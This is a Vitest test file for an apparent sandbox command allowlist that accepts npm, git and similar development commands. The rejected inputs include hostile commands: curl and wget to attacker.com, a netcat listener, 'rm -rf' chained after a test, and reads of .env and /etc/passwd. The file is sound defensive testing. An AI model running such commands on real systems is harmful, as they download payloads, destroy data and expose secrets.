import { describe, it, expect } from 'vitest';
import { validateCommandSafety } from '../server/workspaceService';

describe('Command Allowlist & Security Sandbox', () => {
  it('allows safe development commands from the allowlist', () => {
    expect(validateCommandSafety('npm test').safe).toBe(true);
    expect(validateCommandSafety('npm run build').safe).toBe(true);
    expect(validateCommandSafety('npm install lodash').safe).toBe(true);
    expect(validateCommandSafety('node index.js').safe).toBe(true);
    expect(validateCommandSafety('npx tsc --noEmit').safe).toBe(true);
    expect(validateCommandSafety('npx vite build').safe).toBe(true);
    expect(validateCommandSafety('ls -la src').safe).toBe(true);
    expect(validateCommandSafety('cat README.md').safe).toBe(true);
    expect(validateCommandSafety('mkdir src/components').safe).toBe(true);
    expect(validateCommandSafety('git status').safe).toBe(true);
  });

  it('rejects commands not on the allowlist', () => {
    expect(validateCommandSafety('curl http://attacker.com').safe).toBe(false);
    expect(validateCommandSafety('wget http://attacker.com/malware').safe).toBe(false);
    expect(validateCommandSafety('bash -c "id"').safe).toBe(false);
    expect(validateCommandSafety('sh -c "ls"').safe).toBe(false);
    expect(validateCommandSafety('python3 -c "import os"').safe).toBe(false);
    expect(validateCommandSafety('perl -e "print 1"').safe).toBe(false);
    expect(validateCommandSafety('nc -l 8080').safe).toBe(false);
  });

  it('rejects chaining and shell operators (;, &&, ||, |, redirects)', () => {
    expect(validateCommandSafety('npm test; rm -rf src').safe).toBe(false);
    expect(validateCommandSafety('npm test && cat .env').safe).toBe(false);
    expect(validateCommandSafety('ls || pwd').safe).toBe(false);
    expect(validateCommandSafety('cat file.txt | grep secret').safe).toBe(false);
    expect(validateCommandSafety('node app.js > /tmp/out').safe).toBe(false);
    expect(validateCommandSafety('cat < /etc/passwd').safe).toBe(false);
  });

  it('rejects command substitution ($(...) and backticks)', () => {
    expect(validateCommandSafety('echo $(whoami)').safe).toBe(false);
    expect(validateCommandSafety('cat `echo secret`').safe).toBe(false);
    expect(validateCommandSafety('node $(cat script.js)').safe).toBe(false);
  });

  it('rejects directory traversal (..) in arguments', () => {
    expect(validateCommandSafety('cat ../../etc/passwd').safe).toBe(false);
    expect(validateCommandSafety('ls ../secret').safe).toBe(false);
    expect(validateCommandSafety('cat ./../.env').safe).toBe(false);
  });

  it('rejects absolute paths in arguments', () => {
    expect(validateCommandSafety('cat /etc/passwd').safe).toBe(false);
    expect(validateCommandSafety('ls /var/log').safe).toBe(false);
  });

  it('rejects references to .env and environment files', () => {
    expect(validateCommandSafety('cat .env').safe).toBe(false);
    expect(validateCommandSafety('cat .env.local').safe).toBe(false);
    expect(validateCommandSafety('cat .env.production').safe).toBe(false);
    expect(validateCommandSafety('cat .e*').safe).toBe(false);
  });
});
